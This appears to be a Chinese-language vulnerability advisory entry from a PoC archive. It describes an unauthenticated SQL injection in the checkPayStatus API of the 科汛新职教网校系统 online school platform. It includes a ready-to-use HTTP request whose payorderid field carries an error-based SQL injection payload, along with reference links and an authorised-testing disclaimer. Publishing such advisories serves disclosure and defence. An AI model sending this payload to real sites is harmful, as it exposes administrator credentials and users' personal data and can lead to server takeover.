---
title: 科汛新职教网校系统 checkPayStatus 存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 科汛新职教网校系统
published: '2025-07-20'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9699.html
biupoc_url: https://poc.biu.life/ti/P3fOFal-XckBym4GCQQ5XiDlCE5nB0ozt_6turj4xEyFvq92XvuJVkKk5a4K3Ty7PLu4hgaqUMMljYxazVInZF22tVIh-48nQmbJXLdUd_B5VZfCu83Qn6QmDw
references:
- https://www.gm7.org/archives/28830
- https://ddpoc.com/DVB-2025-9699.html
- https://nosec.org/m/share/5900.html
- https://cn-sec.com/archives/4314624.html
- https://ddpoc.com/news.html
- https://www.gm7.org/archives/32778
- https://blog.csdn.net/user_hs/article/details/144820920
---

# 科汛新职教网校系统 checkPayStatus 存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/P3fOFal-XckBym4GCQQ5XiDlCE5nB0ozt_6turj4xEyFvq92XvuJVkKk5a4K3Ty7PLu4hgaqUMMljYxazVInZF22tVIh-48nQmbJXLdUd_B5VZfCu83Qn6QmDw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：科汛新职教网校系统
- **收录日期**：2025-07-20
- **PoC 状态**：Public

## 描述

科汛新职教网校系统 checkPayStatus 接口存在SQL注入漏洞，未经身份验证的恶意攻击者利用 SQL注入漏洞获取数据库中的信息（例如管理员后台密码、站点用户个人信息）之外，攻击者甚至可以在高权限下向服务器写入命令，进一步获取服务器系统权限。

## PoC

```http
POST /Webapi/Common/checkPayStatus HTTP/1.1
Host: 
Content-Type: application/json

{"payorderid":"1' AND 7755 IN (SELECT (CHAR(113)+CHAR(107)+CHAR(112)+CHAR(122)+CHAR(113)+(SELECT (CASE WHEN (7755=7755) THEN CHAR(49) ELSE CHAR(48) END))+CHAR(113)+CHAR(113)+CHAR(107)+CHAR(107)+CHAR(113)))-- Ahbw","apptoken":"1"}
```

独立文件：[`pocs/2025/2025_科汛新职教网校系统-checkpaystatus-存在sql注入漏洞.http`](../../pocs/2025/2025_科汛新职教网校系统-checkpaystatus-存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-9699.html
- https://www.gm7.org/archives/28830
- https://ddpoc.com/DVB-2025-9699.html
- https://nosec.org/m/share/5900.html
- https://cn-sec.com/archives/4314624.html
- https://ddpoc.com/news.html
- https://www.gm7.org/archives/32778
- https://blog.csdn.net/user_hs/article/details/144820920
